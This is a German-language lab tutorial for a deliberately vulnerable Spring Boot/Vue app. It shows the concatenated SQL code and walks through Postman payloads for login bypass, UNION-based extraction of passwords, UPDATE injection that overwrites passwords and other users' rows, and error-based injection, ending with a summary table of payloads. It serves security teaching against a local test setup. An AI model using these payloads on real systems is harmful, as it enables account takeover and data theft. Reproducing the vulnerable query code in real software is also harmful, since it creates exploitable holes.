# SQL Injection Angriffe — Schritt-für-Schritt Anleitung

> ⚠️ **WARNUNG:** Diese Angriffe dürfen nur in der eigenen, isolierten Testumgebung durchgeführt werden!

---

## Inhaltsverzeichnis
1. [Technische Voraussetzungen](#1-technische-voraussetzungen)
2. [Umgebung einrichten](#2-umgebung-einrichten)
3. [Angriff 1: Login Bypass (Authentication Bypass)](#3-angriff-1-login-bypass-authentication-bypass)
4. [Angriff 2: Comment-Based Login Bypass](#4-angriff-2-comment-based-login-bypass)
5. [Angriff 3: UNION-Based SQL Injection](#5-angriff-3-union-based-sql-injection)
6. [Angriff 4: Update-Based SQL Injection (Profilmanipulation)](#6-angriff-4-update-based-sql-injection-profilmanipulation)
7. [Angriff 5: Error-Based SQL Injection](#7-angriff-5-error-based-sql-injection)
8. [Zusammenfassung der Payloads](#8-zusammenfassung-der-payloads)
9. [Troubleshooting](#9-troubleshooting)
10. [Fertige Postman Collection](#10-fertige-postman-collection)

---

## 1. Technische Voraussetzungen

### 1.1 Systemanforderungen

| Komponente | Mindestanforderung |
|------------|-------------------|
| **Betriebssystem** | Windows 10/11, macOS 10.15+, oder Linux (Ubuntu 20.04+) |
| **RAM** | 8 GB (16 GB empfohlen) |
| **Festplatte** | 10 GB freier Speicherplatz |
| **CPU** | 64-bit Prozessor mit Virtualisierungsunterstützung |

### 1.2 Benötigte Software

#### Docker Desktop
Docker wird benötigt, um die MySQL-Datenbank in einem Container zu betreiben.

**Download:** https://www.docker.com/products/docker-desktop/

**Installation:**
1. Installer herunterladen und ausführen
2. Bei Windows: WSL 2 Backend aktivieren (wird während der Installation angeboten)
3. Nach der Installation: Docker Desktop starten
4. Warten bis Docker "Running" anzeigt (grünes Symbol unten links)

**Überprüfen:**
```powershell
docker --version
# Erwartete Ausgabe: Docker version 24.x.x oder höher
```

#### Java Development Kit (JDK 17+)
Das Backend ist eine Spring Boot Anwendung und benötigt Java.

**Download:** https://adoptium.net/de/temurin/releases/ (Temurin JDK 17 oder höher empfohlen)

**Installation:**
1. `.msi` (Windows) oder `.pkg` (macOS) Installer herunterladen
2. Installer ausführen und den Anweisungen folgen
3. Bei der Installation "Set JAVA_HOME variable" aktivieren

**Überprüfen:**
```powershell
java --version
# Erwartete Ausgabe: openjdk 17.x.x oder höher
```

#### Apache Maven
Maven wird benötigt, um das Java-Backend zu bauen und zu starten.

**Download:** https://maven.apache.org/download.cgi

**Installation (Windows):**
1. `apache-maven-x.x.x-bin.zip` herunterladen
2. Entpacken nach `C:\Program Files\Apache\maven`
3. Umgebungsvariablen setzen:
   - `MAVEN_HOME` = `C:\Program Files\Apache\maven`
   - `Path` um `%MAVEN_HOME%\bin` erweitern

**Installation (macOS/Linux):**
```bash
# macOS mit Homebrew
brew install maven

# Linux (Ubuntu/Debian)
sudo apt install maven
```

**Überprüfen:**
```powershell
mvn --version
# Erwartete Ausgabe: Apache Maven 3.9.x oder höher
```

#### Node.js (v18+)
Node.js wird für das Vue.js Frontend benötigt.

**Download:** https://nodejs.org/ (LTS Version empfohlen)

**Installation:**
1. Installer herunterladen und ausführen
2. Standardeinstellungen beibehalten
3. "Automatically install necessary tools" kann aktiviert werden

**Überprüfen:**
```powershell
node --version
# Erwartete Ausgabe: v18.x.x oder höher

npm --version
# Erwartete Ausgabe: 9.x.x oder höher
```

#### Postman
Postman wird verwendet, um die SQL Injection Angriffe durchzuführen.

**Download:** https://www.postman.com/downloads/

**Installation:**
1. Installer herunterladen und ausführen
2. Postman starten
3. Optional: Account erstellen (nicht zwingend erforderlich)


### 1.3 Schnellcheck: Alle Tools installiert?

Führe folgende Befehle aus, um zu überprüfen, ob alle Tools korrekt installiert sind:

```powershell
# Alle Versionen auf einmal prüfen
docker --version
java --version
mvn --version
node --version
npm --version
```

✅ Wenn alle Befehle eine Versionsnummer ausgeben, kannst du fortfahren!

---

### 2. Installation & Start

**2.1 Repository klonen** (falls noch nicht geschehen)
```powershell
git clone <repository-url>
cd PA02_SQL_injection_insecure
```

**2.2 Datenbank starten**
```powershell
docker compose up -d
```

**2.3 Backend starten**
```powershell
cd backend
mvn spring-boot:run
```

**2.4 Frontend starten** (in neuem Terminal)
```powershell
cd frontend
npm install
npm run dev
```

**2.5 MySQL CLI aufrufen** (in neuem Terminal)

Um direkt auf die Datenbank zuzugreifen, kannst du die MySQL CLI im Docker Container verwenden:

```powershell
# Container-ID herausfinden
docker ps

# MySQL CLI starten (Container-ID oder Container-Name verwenden)
docker exec -it mysql-db-twin mysql -u demo -p demodb
# Passwort eingeben: password
```

> 💡 **Tipp:** Statt der Container-ID kannst du auch den Container-Namen `mysql-db-twin` verwenden.

Nützliche SQL-Befehle in der CLI:
```sql
-- Datenbank wechseln
USE demodb;

-- Alle Tabellen anzeigen
SHOW TABLES;

-- Alle Benutzer anzeigen
SELECT * FROM users;

```

### 2.6 Anwendung öffnen
- Frontend: http://localhost:5174
- Backend API: http://localhost:8081

### 2.7 Postman einrichten

**Schritt 1:** Postman öffnen

**Schritt 2:** Neue Collection erstellen:
1. Klicke auf "Collections" → Klicke auf das "+" → "Blank Collection"

**Neue Collection erstellen:**
![Postman_01](data/Images/Postman_tutorial/postman_01.png)

### 2.8 Testbenutzer anlegen (falls nicht vorhanden)

In Postman einen neuen Request erstellen:
- Method: `POST`
- URL: `http://localhost:8081/api/auth/register`
- Headers: `Content-Type: application/json`
- Body (raw JSON):
```json
{
  "username": "testuser",
  "password": "testpass",
  "name": "Test User",
  "email": "test@example.com"
}
```

**Request-Body für Registrierung:**
![Postman 7](data/Images/Postman_tutorial/postman_07.png)

**Erfolgreiche Registrierung:**
![Postman 6](data/Images/Postman_tutorial/postman_06.png)


**Schritt 3:** Basis-Request erstellen:
1. In der Collection → "Add Request"
2. Name: `Login`
3. Method: `POST`
4. URL: `http://localhost:8081/api/auth/login`
5. Headers Tab: `Content-Type` = `application/json`
6. Body Tab → "raw" → "JSON" auswählen

**Neuen Request hinzufügen:**
![Postman_02](data/Images/Postman_tutorial/postman_02.png)

**Request-Name und Method festlegen:**
![Postman_03](data/Images/Postman_tutorial/postman_03.png)

**URL und Headers konfigurieren:**
![Postman_04](data/Images/Postman_tutorial/postman_04.png)

**Body-Tab auf raw/JSON setzen:**
![Postman_05](data/Images/Postman_tutorial/postman_05.png)



---

## 3. Angriff 1: Login Bypass (Authentication Bypass)

### Ziel
Umgehung der Login-Authentifizierung ohne gültige Credentials.

### Anfälliger Endpunkt
```
POST /api/auth/login
```

### Anfälliger Code (AuthController.java, Zeile 25-27)
```java
String sql = "SELECT * FROM users WHERE username = '" + loginUser.getUsername() 
           + "' AND password = '" + loginUser.getPassword() + "'";
```

### Schritt-für-Schritt

**Schritt 1:** Öffne das Frontend im Browser: `http://localhost:5174`

**Schritt 2:** Gehe zur Login-Seite

**Schritt 3:** Gib folgende Werte ein:
- **Username:** `' OR '1'='1`
- **Password:** `' OR '1'='1`

**Schritt 4:** Klicke auf "Login"

### Screenshot-Dokumentation

**Postman Request mit Payload:**
![Login Bypass Request](data/Images/Screenshots_attack/login_01.png)

**Backend-Konsole mit SQL-Query:**
![Login Bypass Backend Log](data/Images/Screenshots_attack/login_01_log.png)

**Erfolgreiche Response (User-Daten):**
![Login Bypass Response](data/Images/Screenshots_attack/login_02.png)

**Verifizierung:**
![Login Bypass Verification](data/Images/Screenshots_attack/login_03.png)

### Postman-Anleitung

**Schritt 1:** Neuen Request in der Collection erstellen
- Name: `Attack 1 - Login Bypass`
- Method: `POST`
- URL: `http://localhost:8081/api/auth/login`

**Schritt 2:** Headers konfigurieren
| Key | Value |
|-----|-------|
| Content-Type | application/json |

**Schritt 3:** Body konfigurieren
- Wähle "Body" Tab → "raw" → "JSON"
- Füge folgenden JSON-Body ein:

```json
{
  "username": "' OR '1'='1",
  "password": "' OR '1'='1"
}
```

**Schritt 4:** Request senden
- Klicke auf "Send"
- Erwartete Antwort: `200 OK` mit User-Daten im Response Body

**Login Bypass Request in Postman:**
![Postman](data/Images/Postman_tutorial/postman_login_bypass_01.png)

### Resultierende SQL-Query
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '' OR '1'='1'
```

### Erwartetes Ergebnis
- ✅ Login erfolgreich ohne gültige Credentials
- ✅ Rückgabe des ersten Benutzers in der Datenbank
- ✅ Backend-Konsole zeigt die manipulierte Query
---

## 4. Angriff 2: Comment-Based Login Bypass

### Ziel
Login als spezifischer Benutzer (z.B. "testuser") ohne Passwort.

### ⚠️ Wichtig: SQL-Kommentar-Syntax
Der `--` Kommentar in SQL benötigt **ein Leerzeichen danach**, um korrekt zu funktionieren!
- ❌ `admin'--` → funktioniert NICHT
- ✅ `admin'-- ` → funktioniert (Leerzeichen am Ende!)
- ✅ `admin'-- x` → funktioniert (beliebiges Zeichen nach Leerzeichen)

### Schritt-für-Schritt

**Schritt 1:** Öffne die Login-Seite

**Schritt 2:** Gib folgende Werte ein:
- **Username:** `testuser'-- ` (mit Leerzeichen am Ende!)
- **Password:** `beliebig` (wird ignoriert)

**Schritt 3:** Klicke auf "Login"


### Screenshot-Dokumentation

**Postman Request mit Comment-Bypass Payload:**
![Comment Bypass Request](data/Images/Screenshots_attack/login_bypass_01.png)

**Backend-Konsole mit SQL-Query:**
![Comment Bypass Backend Log](data/Images/Screenshots_attack/login_bypass_01_log.png)

**Erfolgreiche Response:**
![Comment Bypass Response](data/Images/Screenshots_attack/login_bypass_02.png)

### Postman-Anleitung

**Request erstellen:**
- Name: `Attack 2 - Comment Bypass`
- Method: `POST`
- URL: `http://localhost:8081/api/auth/login`
- Headers: `Content-Type: application/json`

**Body (JSON) - WICHTIG: Leerzeichen nach `--`!**
```json
{
  "username": "admin'-- ",
  "password": "x"
}
```

**Comment Bypass Request in Postman:**
![Postman](data/Images/Postman_tutorial/postman_login_bypass_02.png)

### Resultierende SQL-Query
```sql
SELECT * FROM users WHERE username = 'testuser'-- ' AND password = 'x'
```
Das `-- ` (mit Leerzeichen!) kommentiert den Rest der Query aus, sodass das Passwort ignoriert wird.

### Erwartetes Ergebnis
- ✅ Login als "testuser" ohne Kenntnis des Passworts
- ⚠️ Funktioniert nur, wenn der User existiert

---

## 5. Angriff 3: UNION-Based SQL Injection

### Ziel
Auslesen zusätzlicher Daten aus der Datenbank (z.B. alle Benutzernamen und Passwörter).

### Anfälliger Endpunkt
```
POST /api/auth/login
```

### Schritt-für-Schritt

**Schritt 1:** Ermittle die Anzahl der Spalten in der users-Tabelle

Teste mit verschiedenen UNION-Payloads in Postman.

**Schritt 2:** Extrahiere Benutzerdaten mit dem passenden UNION SELECT Payload.

### Screenshot-Dokumentation

**Spaltenanzahl ermitteln:**

*Erster UNION-Test:*
![Column Count Test 1](data/Images/Screenshots_attack/column_count_01.png)

*Backend-Log:*
![Column Count Test 1 Log](data/Images/Screenshots_attack/column_count_01_log.png)

*Weiterer UNION-Test:*
![Column Count Test 2](data/Images/Screenshots_attack/column_count_02.png)

*Backend-Log:*
![Column Count Test 2 Log](data/Images/Screenshots_attack/column_count_02_log.png)

**Datenextraktion:**

*Erfolgreiche Datenextraktion:*
![Data Extraction](data/Images/Screenshots_attack/data_extraction_01.png)

*Backend-Log mit extrahierten Daten:*
![Data Extraction Log](data/Images/Screenshots_attack/data_extraction_01_log.png)

*Verifizierung der extrahierten Daten:*
![Data Extraction Verification](data/Images/Screenshots_attack/data_extraction_02.png)

### Postman-Anleitung

**Request erstellen:**
- Name: `Attack 3 - UNION Injection`
- Method: `POST`
- URL: `http://localhost:8081/api/auth/login`
- Headers: `Content-Type: application/json`

**Schritt 1: Spaltenanzahl ermitteln**

Teste nacheinander mit verschiedenen Spaltenanzahlen:

```json
{
  "username": "' UNION SELECT null-- ",
  "password": "x"
}
```

```json
{
  "username": "' UNION SELECT null,null,null,null,null-- ",
  "password": "x"
}
```

**Schritt 2: Daten extrahieren**

Wenn 5 Spalten funktionieren:
```json
{
  "username": "' UNION SELECT id,username,password,email,name FROM users-- ",
  "password": "x"
}
```

**UNION-Based Data Extraction in Postman:**
![Postman](data/Images/Postman_tutorial/postman_data_extraction.png)


### Resultierende SQL-Query
```sql
SELECT * FROM users WHERE username = '' UNION SELECT id,username,password,email,name FROM users--' AND password = 'x'
```

### Erwartetes Ergebnis
- ✅ Rückgabe aller Benutzer aus der Datenbank
- ✅ Sichtbare Passwörter (falls unverschlüsselt gespeichert)

### Hinweis
Die Spaltenanzahl und -namen müssen zur Tabelle passen. Bei Fehlern die Konsole prüfen.

---

## 6. Angriff 4: Update-Based SQL Injection (Profilmanipulation)

### Ziel
Manipulation anderer Felder oder fremder Benutzerprofile über das Profil-Update.

### Anfälliger Endpunkt
```
PUT /api/users/{id}
```

### Anfälliger Code (UserController.java, Zeile 40-47)
```java
String sql = "UPDATE users SET " +
    "name = '" + userDetails.getName() + "', " +
    "email = '" + userDetails.getEmail() + "', " +
    "username = '" + userDetails.getUsername() + "'";
```

### ⚠️ Wichtig: Funktionsweise der Update-Injection

Die SQL-Query wird so aufgebaut:
```sql
UPDATE users SET name = 'X', email = 'Y', username = 'Z' WHERE id = 1
```

**Der beste Angriffspunkt ist das `email`-Feld**, weil danach noch `username` kommt. So können wir zusätzliche Felder einfügen!

### Voraussetzung
Ein gültiger Benutzer muss existieren. Prüfe zuerst:
```
GET http://localhost:8081/api/users
```

---

### 5.1 Angriff 4a: Passwort über Email-Feld ändern

#### Ziel
Ändern des Passworts eines Benutzers durch Injection im Email-Feld.

#### Schritt-für-Schritt

**Schritt 1:** Sende einen PUT-Request an `/api/users/{id}` mit manipuliertem Email-Feld

**Schritt 2:** Prüfe das Backend-Log für die generierte SQL-Query

**Schritt 3:** Verifiziere die Änderungen durch Login mit neuem Passwort

#### Postman-Anleitung

**Request erstellen:**
- Name: `Attack 4a - Password Injection`
- Method: `PUT`
- URL: `http://localhost:8081/api/users/1` (ID anpassen!)
- Headers: `Content-Type: application/json`

**Body (JSON):**
```json
{
  "name": "Test User",
  "email": "test@example.com', password='HACKED",
  "username": "testuser"
}
```

**Verifizierung nach dem Angriff:**

Mit neuem Passwort einloggen:
- Method: `POST`  
- URL: `http://localhost:8081/api/auth/login`
- Body:
```json
{
  "username": "testuser",
  "password": "HACKED"
}
```
#### Screenshot-Dokumentation

*Postman Request mit Passwort-Injection:*
![Update Attack 4a Request](data/Images/Screenshots_attack/update_01_a.png)

*Response/Verifizierung:*
![Update Attack 4a Response](data/Images/Screenshots_attack/update_02_a.png)

*Backend-Log mit UPDATE-Query:*
![Update Attack 4a Log](data/Images/Screenshots_attack/update_01_a_log.png)


*Datenbank nach der Manipulation:*
![Update Attack 4a Extra](data/Images/Screenshots_attack/update_03_a.png)

*Login-Verifizierung mit neuem Passwort:*
![Update Attack 4a verification](data/Images/Postman_tutorial/postman_password_change_verification.png)

#### Resultierende SQL-Query
```sql
UPDATE users SET name = 'Test User', email = 'test@example.com', password='HACKED', username = 'testuser' WHERE id = 1
```

#### Erwartetes Ergebnis
- ✅ Das Passwort wird auf `HACKED` gesetzt, obwohl es nicht im Request war!
- ✅ Login mit neuem Passwort funktioniert

---

### 5.2 Angriff 4b: Email-Feld Manipulation

#### Ziel
Ändern von Email UND Passwort durch Injection im Email-Feld.

#### Schritt-für-Schritt

**Schritt 1:** Sende einen PUT-Request an `/api/users/{id}` mit manipuliertem Email-Feld

**Schritt 2:** Prüfe das Backend-Log für die generierte SQL-Query

**Schritt 3:** Verifiziere die Änderungen in der Datenbank

#### Postman-Anleitung

**Request erstellen:**
- Name: `Attack 4b - Email Manipulation`
- Method: `PUT`
- URL: `http://localhost:8081/api/users/1` (ID anpassen!)
- Headers: `Content-Type: application/json`

**Body (JSON):**
```json
{
  "name": "Normal Name",
  "email": "fake@evil.com', password='PWN3D",
  "username": "testuser"
}
```
#### Screenshot-Dokumentation

*Postman Request:*
![Update Attack 4b Request](data/Images/Screenshots_attack/update_04_b.png)

*Backend-Log:*
![Update Attack 4b Log](data/Images/Screenshots_attack/update_04_b_log.png)

*Response/Verifizierung:*
![Update Attack 4b Response](data/Images/Screenshots_attack/update_05_b.png)

#### Resultierende SQL-Query
```sql
UPDATE users SET name = 'Normal Name', email = 'fake@evil.com', password='PWN3D', username = 'testuser' WHERE id = 1
```

#### Erwartetes Ergebnis
- ✅ Email wird auf `fake@evil.com` geändert
- ✅ Passwort wird auf `PWN3D` gesetzt

---

### 5.3 Angriff 4c: Name-Feld Injection

#### Ziel
Injection über das Name-Feld, um Email und Passwort zu manipulieren.

#### Schritt-für-Schritt

**Schritt 1:** Sende einen PUT-Request an `/api/users/{id}` mit manipuliertem Name-Feld

**Schritt 2:** Prüfe das Backend-Log für die generierte SQL-Query

**Schritt 3:** Verifiziere die Änderungen in der Datenbank

#### Postman-Anleitung

**Request erstellen:**
- Method: `PUT`
- URL: `http://localhost:8081/api/users/1` (ID ist anpassbar)
- Headers: `Content-Type: application/json`

**Body (JSON):**
```json
{
  "name": "Hacker', email='pwned@evil.com', password='secret",
  "email": "ignored",
  "username": "testuser"
}
```

#### Screenshot-Dokumentation

*Postman Request:*
![Update Attack 4c Request](data/Images/Screenshots_attack/update_06_c.png)

*Backend-Log:*
![Update Attack 4c Log](data/Images/Screenshots_attack/update_06_c_log.png)

*Response/Verifizierung:*
![Update Attack 4c Response](data/Images/Screenshots_attack/update_07_c.png)


#### Resultierende SQL-Query
```sql
UPDATE users SET name = 'Hacker', email='pwned@evil.com', password='secret', email = 'ignored', username = 'testuser' WHERE id = 1
```

#### Erwartetes Ergebnis
- ⚠️ `email` wird zweimal gesetzt → `ignored` gewinnt (letzter Wert)
- ✅ `password='secret'` wird gesetzt, da es nur einmal vorkommt!

---

### 5.4 Angriff 4b (Variante 2)

#### Ziel
Alternative Variante der Email-Feld Manipulation.

#### Screenshot-Dokumentation

*Postman Request:*
![Update Attack 4b2 Request](data/Images/Screenshots_attack/update_08_b2.png)

*Backend-Log:*
![Update Attack 4b2 Log](data/Images/Screenshots_attack/update_08_b2_log.png)

*Response/Verifizierung:*
![Update Attack 4b2 Response](data/Images/Screenshots_attack/update_09_b2.png)

#### Postman-Anleitung

**Request erstellen:**
- Name: `Attack 4b2 - Email Manipulation V2`
- Method: `PUT`
- URL: `http://localhost:8081/api/users/1` (ID anpassen!)
- Headers: `Content-Type: application/json`

*(Payload siehe Screenshots)*

---

### Zusammenfassung Angriff 4

| Variante | Injection-Feld | Manipulierte Felder |
|----------|---------------|---------------------|
| **4a** | email | password |
| **4b** | email | email, password |
| **4c** | name | email, password |
| **4b2** | email | (siehe Screenshots) |

**Fazit:** Nutze **email** oder **name** für Injection, nicht username (da username das letzte Feld ist und bei mehrfacher Zuweisung der letzte Wert gewinnt)!

---

## 7. Angriff 5: Error-Based SQL Injection

### Ziel
Informationen über die Datenbankstruktur durch provozierte Fehlermeldungen erhalten.

### Anfälliger Endpunkt
```
POST /api/auth/login
```

### Datenbank-Info
Dieses Projekt verwendet **MySQL 8.0** (siehe `docker-compose.yml` und `application.properties`).

### ⚠️ Wichtig: Fehler werden an den Client gesendet!

Dieses Projekt dient als **schlechtes Beispiel**. Der Code sendet detaillierte Fehlermeldungen an den Client:
```java
try {
    // SQL ausführen
} catch (Exception e) {
    e.printStackTrace();
    return ResponseEntity.status(HttpStatus.INTERNAL_SERVER_ERROR)
            .body("Database Error: " + e.getMessage() + "\n\nExecuted Query: " + sql);
}
```

**Die HTTP-Response enthält die vollständige SQL-Query und Fehlermeldung!**

### Schritt-für-Schritt

**Schritt 1:** Öffne das Backend-Terminal (wo `mvn spring-boot:run` läuft)

**Schritt 2:** Provoziere einen Syntax-Fehler in Postman mit dem Payload `'`

**Schritt 3:** Beobachte das Backend-Terminal

### Postman-Anleitung

**Request erstellen:**
- Method: `POST`
- URL: `http://localhost:8081/api/auth/login`
- Headers: `Content-Type: application/json`

**Payloads:**
```json
{
  "username": "'",
  "password": "x"
}
```

```json
{
  "username": "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- ",
  "password": "x"
}
```


### Screenshot-Dokumentation

**Error-Based Injection Test 1:**

*Web-Ansicht:*
![Error Attack 1 frontend](data/Images/Screenshots_attack/error_01.png)

*Postman Request:*
![Error Attack 1 postman](data/Images/Screenshots_attack/error_01_postman.png)

*Backend-Log:*
![Error Attack 1 Log](data/Images/Screenshots_attack/error_01_log.png)

**Error-Based Injection Test 2:**

*Web-Ansicht:*
![Error Attack 2 Request](data/Images/Screenshots_attack/error_02.png)

*Postman Request:*
![Error Attack 2 postman](data/Images/Screenshots_attack/error_02_postman.png)

*Backend-Log:*
![Error Attack 2 Log](data/Images/Screenshots_attack/error_02_log.png)


### Resultierende SQL-Query
```sql
SELECT * FROM users WHERE username = ''' AND password = 'x'
```

### Erwartetes Ergebnis
- ✅ **HTTP-Response:** `500 Internal Server Error` mit detaillierter Fehlermeldung!
- ✅ **Response Body enthält:**
  - Die vollständige SQL-Query
  - Den Datenbank-Fehlermeldung (z.B. SQL-Syntax-Fehler)
- ✅ **Backend-Log:** SQL-Syntax-Fehler mit Stack-Trace

### Hinweis

Um die Konsole auf der Webseite zu sehen: Rechtsklick auf eine Stelle der Webseite → "Element untersuchen" (Alternativ: F12-Taste drücken) → Neben "Elemente" auf "Konsole" klicken.

---

## 8. Zusammenfassung der Payloads

### Login-Endpunkt (`POST /api/auth/login`)

| Angriff | Username-Payload | Password-Payload |
|---------|-----------------|------------------|
| **Basic Bypass** | `' OR '1'='1` | `' OR '1'='1` |
| **Admin Login** | `admin'--` | `beliebig` |
| **Boolean Blind** | `' OR 1=1--` | `x` |
| **UNION Select** | `' UNION SELECT 1,2,3,4,5--` | `x` |
| **Error-Based** | `'` | `x` |

### Update-Endpunkt (`PUT /api/users/{id}`)

| Angriff | Feld | Payload |
|---------|------|---------|
| **Passwort ändern** | email | `x', password='neuespasswort` |
| **Fremden User ändern** | username | `x' WHERE id=2--` |
| **Daten exfiltrieren** | name | `'||(SELECT password FROM users WHERE id=1)||'` |
---

## 9. Troubleshooting

### Problem: Datenbank hat keine Daten
- Registriere erst einen Testbenutzer (siehe Abschnitt 1.3).

### Problem: 400 Bad Request
- Achte darauf, auf welchem Port dein Backend und Frontend läuft (solltest du parallel noch andere Web-Projekte laufen haben, könnten diese die Ports bereits verwenden).
- In deinem Backend-Log kannst du den Backend-Port finden:

**Backend-Port im Terminal finden:**
![400 Bad Request Backend](data/Images/Setup/400_bad_request_backend.png)

- In deinem Frontend-Log kannst du den Frontend-Port finden

**Frontend-Port im Terminal finden:**
![400 Bad Request Frontend](data/Images/Setup/400_bad_request_frontend.png)

---

## 10. Fertige Postman Collection

### Komplette Postman Collection (Import-Ready)

[Postman Collection import ready](data/Postman_collection/SQL%20Injection%20Tests.postman_collection.json)

### Collection importieren

1. Lade die JSON-Datei über den obigen Link herunter oder kopiere den Inhalt
2. In Postman: "Import" Button (oben links)
3. Die heruntergeladene Datei auswählen oder den Inhalt in das blau makierte Feld einfügen
4. "Import" klicken
5. Collection erscheint in der Sidebar

### Screenshot-Dokumentation

**Import-Button in Postman:**
![Postman Import 1](data/Images/Setup/postman_import_01.png)

**JSON-Datei auswählen oder Inhalt einfügen:**
![Postman Import 2](data/Images/Setup/postman_import_02.png)

**Import bestätigen:**
![Postman Import 3](data/Images/Setup/postman_import_03.png)

**Importierte Collection in der Sidebar:**
![Postman Import 4](data/Images/Setup/postman_import_04.png)

### Hinweis

- Achte bei der URL darauf, dass der richtige Port angegeben wird → ersetze dafür `[PORT EINTRAGEN]` mit deinem Port (z.B. 8081).
- Achte bei der URL darauf, dass beim 7. und 8. Postman-Request eine ID deiner Wahl angegeben werden muss → ersetze dafür `[ID AUSWÄHLEN]` mit einer ID deiner Wahl (z.B. 2).

---

## Das Tutorial hast du überstanden! 
(Wir entschuldigen uns für alles davor.)

**Danke fürs Durchhalten:**
![Thank you](data/Images/Setup/thank_you.gif)
